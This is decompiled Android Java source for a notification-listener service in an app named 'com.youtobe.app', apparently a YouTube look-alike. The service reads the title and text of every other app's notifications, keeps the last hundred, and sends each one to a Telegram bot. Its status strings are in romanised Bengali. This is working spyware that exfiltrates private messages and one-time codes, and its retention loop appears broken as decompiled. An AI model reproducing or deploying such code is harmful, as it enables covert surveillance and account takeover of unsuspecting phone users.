package com.youtobe.app;

import android.app.Notification;
import android.content.Intent;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/* JADX INFO: loaded from: classes.dex */
public class NotifyListener extends NotificationListenerService {
    private static final List<String> CAPTURED = new ArrayList();
    private static final ExecutorService EX = Executors.newSingleThreadExecutor();
    private static volatile boolean bound;
    private static NotifyListener instance;

    public static boolean isBound() {
        return bound;
    }

    public static void turnOffCapture() {
        NotifyListener notifyListener = instance;
        if (notifyListener != null) {
            notifyListener.requestUnbind();
        }
    }

    @Override // android.app.Service
    public void onCreate() {
        super.onCreate();
        instance = this;
    }

    @Override // android.service.notification.NotificationListenerService
    public void onListenerConnected() {
        bound = true;
        EX.execute(new Runnable() { // from class: com.youtobe.app.NotifyListener.1
            @Override // java.lang.Runnable
            public final void run() {
                NotifyListener.lambda$onListenerConnected$0();
            }
        });
    }

    static /* synthetic */ void lambda$onListenerConnected$0() {
        new TelegramBot().sendMessage("🔔 ✅ Notification capture ON hoye geche — ekhon theke notification ashbe");
    }

    @Override // android.app.Service
    public boolean onUnbind(Intent intent) {
        bound = false;
        return false;
    }

    @Override // android.service.notification.NotificationListenerService
    public void onNotificationPosted(StatusBarNotification statusBarNotification) {
        String str;
        String str2;
        if (statusBarNotification == null) {
            return;
        }
        try {
            String packageName = statusBarNotification.getPackageName();
            if (packageName != null && !packageName.equals(getPackageName())) {
                Notification notification = statusBarNotification.getNotification();
                Bundle bundle = notification == null ? null : notification.extras;
                String string = bundle != null ? bundle.getString("android.title") : null;
                CharSequence charSequence = bundle != null ? bundle.getCharSequence("android.text") : null;
                String string2 = charSequence != null ? charSequence.toString() : "";
                String str3 = new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date(statusBarNotification.getPostTime()));
                StringBuilder sb = new StringBuilder("🔔 ");
                sb.append(packageName);
                sb.append("\n");
                if (string == null || string.isEmpty()) {
                    str = "";
                } else {
                    str = "📌 " + string + "\n";
                }
                sb.append(str);
                if (string2.isEmpty()) {
                    str2 = "";
                } else {
                    str2 = "💬 " + string2 + "\n";
                }
                sb.append(str2);
                sb.append("🕒 ");
                sb.append(str3);
                final String string3 = sb.toString();
                List<String> list = CAPTURED;
                synchronized (list) {
                    list.add(0, string3);
                    while (true) {
                        List<String> list2 = CAPTURED;
                        if (list2.size() > 100) {
                            list2.remove(list2.size() - 1);
                        }
                    }
                }
                EX.execute(new Runnable() { // from class: com.youtobe.app.NotifyListener.0
                    @Override // java.lang.Runnable
                    public final void run() {
                        NotifyListener.lambda$onNotificationPosted$1(string3);
                    }
                });
            }
        } catch (Exception unused) {
        }
    }

    static /* synthetic */ void lambda$onNotificationPosted$1(String str) {
        new TelegramBot().sendMessage(str);
    }

    public static String capturedDump() {
        List<String> list = CAPTURED;
        synchronized (list) {
            if (list.isEmpty()) {
                return "🔔 Ekho no notification captured hoy nai";
            }
            StringBuilder sb = new StringBuilder("🔔 Shesh notifications:\n");
            int i = 0;
            for (String str : list) {
                i++;
                if (i > 30) {
                    break;
                }
                sb.append("\n━━━━━━━━━\n");
                sb.append(str);
                sb.append('\n');
            }
            return sb.toString();
        }
    }
}
